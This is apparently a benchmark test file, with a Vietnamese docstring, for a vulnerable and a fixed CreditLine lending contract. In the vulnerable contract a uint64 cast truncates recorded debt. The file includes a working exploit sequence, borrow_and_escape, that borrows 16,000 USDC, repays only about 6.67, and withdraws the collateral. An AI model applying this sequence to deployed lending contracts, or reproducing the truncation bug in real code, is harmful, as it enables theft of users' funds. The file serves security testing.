"""
Cặp arith/CreditLine (.sol): ép kiểu uint64 cắt bớt khoản nợ.
Bối cảnh: CreditLine có 100.000 USDC; attacker có 10 WETH (giá cố định 2.000 → hạn mức 16.000 USDC).
Kịch bản: attacker thế chấp 10 WETH, vay 16.000 USDC (nợ chỉ được ghi 16.000e18 mod 2^64 ≈ 6,67 USDC),
          trả số nợ đã ghi, rút lại 10 WETH.
  Vuln : attacker giữ ≈ 15.993 USDC và lấy lại đủ 10 WETH.
  Fixed: nợ ghi đủ 16.000 → muốn rút WETH phải trả đủ → không có lãi.
"""
import boa
import pytest

from tests.conftest import E18, MAX_UINT, load_dev

GROUP, EXT = "arith", ".sol"
BORROW = 16_000 * E18


def setup_line(name, weth, usdc):
    line = load_dev(GROUP, name + EXT, weth.address, usdc.address)
    usdc.mint(line.address, 100_000 * E18)
    return line


@pytest.fixture(params=["Vuln_CreditLine", "Fixed_CreditLine"])
def line(request, weth, usdc):
    return setup_line(request.param, weth, usdc)


def test_normal_usage(line, weth, usdc, alice):
    """Khoản vay nhỏ (10 USDC): ghi nợ đúng, còn nợ thì không rút thế chấp, trả xong thì rút được."""
    weth.mint(alice, E18)
    with boa.env.prank(alice):
        weth.approve(line.address, MAX_UINT)
        usdc.approve(line.address, MAX_UINT)
        line.depositCollateral(E18)
        with boa.reverts("undercollateralized"):
            line.borrow(1_600 * E18 + 1)
        line.borrow(10 * E18)
        assert line.debt(alice) == 10 * E18
        with boa.reverts("has debt"):
            line.withdrawCollateral(E18)
        line.repay(10 * E18)
        line.withdrawCollateral(E18)
    assert weth.balanceOf(alice) == E18 and usdc.balanceOf(alice) == 0


def borrow_and_escape(line, weth, usdc, attacker):
    weth.mint(attacker, 10 * E18)
    with boa.env.prank(attacker):
        weth.approve(line.address, MAX_UINT)
        usdc.approve(line.address, MAX_UINT)
        line.depositCollateral(10 * E18)
        line.borrow(BORROW)
        line.repay(line.debt(attacker))
        line.withdrawCollateral(10 * E18)


def test_exploit_vuln(weth, usdc, attacker):
    line = setup_line("Vuln_CreditLine", weth, usdc)
    borrow_and_escape(line, weth, usdc, attacker)
    assert weth.balanceOf(attacker) == 10 * E18
    assert usdc.balanceOf(attacker) == BORROW - BORROW % 2**64 and usdc.balanceOf(attacker) > 15_990 * E18


def test_exploit_fixed(weth, usdc, attacker):
    line = setup_line("Fixed_CreditLine", weth, usdc)
    borrow_and_escape(line, weth, usdc, attacker)
    assert weth.balanceOf(attacker) == 10 * E18 and usdc.balanceOf(attacker) == 0
